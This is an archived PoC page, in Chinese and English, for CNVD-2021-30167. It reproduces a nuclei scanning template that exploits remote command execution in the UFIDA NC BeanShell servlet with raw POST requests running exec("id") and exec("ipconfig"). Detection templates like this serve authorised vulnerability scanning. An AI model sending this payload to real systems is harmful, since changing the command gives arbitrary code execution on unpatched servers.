---
title: 'CNVD-2021-30167: UFIDA NC BeanShell Remote Command Execution'
cve: ''
severity: 高危
type: ''
vendor: ''
product: UFIDA NC
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/cnvd/2021/CNVD-2021-30167.yaml
biupoc_url: https://poc.biu.life/ti/72wBFVeqoeLObhtHEgMDiim6seo1SKPdepAnGnfSSuWIMuCTIU1WcsG3V7Gg0Gw-cR4B58ztU3MBd1dFevJ11SBRf79j-_WsezAXH9cbuICkng1R
references:
- https://www.cnvd.org.cn/flaw/show/CNVD-2021-30167
- https://github.com/ping-0day/templates/blob/main/CNVD-2021-30167.yaml
- https://www.huaweicloud.com/intl/en-us/notice/20210604101733215.html
- https://www.cnblogs.com/pursue-security/p/17685141.html
- https://cert.360.cn/warning/detail?id=c71154c0c1dd15ffcd85aee8c777ef15
- https://github.com/ImLazyB0y/Yonyou-BeanShell-RCE
- https://nvd.nist.gov/vuln/detail/CVE-2025-34039
- https://github.com/advisories/GHSA-r7hr-5f7j-xxrw
- https://vulncheck.com/advisories/yonyou-ufida-nc-beanshell-code-injection
- https://s4e.io/tools/ufida-nc-remote-code-execution-cnvd-2021-30167
---

# CNVD-2021-30167: UFIDA NC BeanShell Remote Command Execution

> 数据来源：[BiuPoC](https://poc.biu.life/ti/72wBFVeqoeLObhtHEgMDiim6seo1SKPdepAnGnfSSuWIMuCTIU1WcsG3V7Gg0Gw-cR4B58ztU3MBd1dFevJ11SBRf79j-_WsezAXH9cbuICkng1R) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：UFIDA NC
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

UFIDA NC BeanShell contains a remote command execution vulnerability in the bsh.servlet.BshServlet program.

## PoC

```yaml
id: CNVD-2021-30167

info:
  name: UFIDA NC BeanShell Remote Command Execution
  author: pikpikcu
  severity: critical
  description: UFIDA NC BeanShell contains a remote command execution vulnerability in the bsh.servlet.BshServlet program.
  reference:
    - https://mp.weixin.qq.com/s/FvqC1I_G14AEQNztU0zn8A
    - https://www.cnvd.org.cn/webinfo/show/6491
    - https://chowdera.com/2022/03/202203110138271510.html
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:H
    cvss-score: 10
    cwe-id: CWE-77
  metadata:
    max-request: 2
  tags: cnvd2021,cnvd,beanshell,rce,yonyou,vuln

http:
  - raw:
      - | #linux
        POST /servlet/~ic/bsh.servlet.BshServlet HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded

        bsh.script=exec("id");
      - | #windows
        POST /servlet/~ic/bsh.servlet.BshServlet HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded

        bsh.script=exec("ipconfig");

    matchers-condition: and
    matchers:
      - type: regex
        regex:
          - "uid="
          - "Windows IP"
        condition: or

      - type: word
        words:
          - "BeanShell Test Servlet"

      - type: status
        status:
          - 200
# digest: 4a0a00473045022054ff15bb2fa9d61bb8455941a58bf7d3bb88f654ba5cf6cb86abbe231fe8acad022100f463d07451e117c23371548015935ec8ed301a5a224642a653596baaaa8d1ce8:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_cnvd-2021-30167-ufida-nc-beanshell-remote-command-execution.yaml`](../../pocs/2025/2025_cnvd-2021-30167-ufida-nc-beanshell-remote-command-execution.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/cnvd/2021/CNVD-2021-30167.yaml
- https://www.cnvd.org.cn/flaw/show/CNVD-2021-30167
- https://github.com/ping-0day/templates/blob/main/CNVD-2021-30167.yaml
- https://www.huaweicloud.com/intl/en-us/notice/20210604101733215.html
- https://www.cnblogs.com/pursue-security/p/17685141.html
- https://cert.360.cn/warning/detail?id=c71154c0c1dd15ffcd85aee8c777ef15
- https://github.com/ImLazyB0y/Yonyou-BeanShell-RCE
- https://nvd.nist.gov/vuln/detail/CVE-2025-34039
- https://github.com/advisories/GHSA-r7hr-5f7j-xxrw
- https://vulncheck.com/advisories/yonyou-ufida-nc-beanshell-code-injection
- https://s4e.io/tools/ufida-nc-remote-code-execution-cnvd-2021-30167
